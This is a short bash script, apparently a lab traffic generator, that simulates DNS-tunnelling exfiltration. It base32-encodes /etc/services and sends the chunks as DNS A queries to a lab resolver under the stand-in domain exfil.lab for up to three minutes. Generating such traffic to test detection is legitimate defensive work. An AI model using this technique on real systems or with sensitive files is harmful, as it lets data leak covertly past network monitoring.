#!/bin/bash
# Modern: DNS tunnelling exfiltration. A local file (/etc/services, ~12 KB) is base32-encoded and
# sent as 50-character labels of A queries to <chunk>.<seq>.exfil.lab at ~8 queries/s, 180 s max.
END=$((SECONDS + 180))
i=0
while [ $SECONDS -lt $END ]; do
    base32 -w 50 /etc/services | tr -d '=' | tr 'A-Z' 'a-z' | while read -r chunk; do
        [ $SECONDS -ge $END ] && break
        dig +short +tries=1 +time=1 @172.30.0.10 "$chunk.$i.exfil.lab" A >/dev/null
        i=$((i + 1))
        sleep 0.12
    done
done
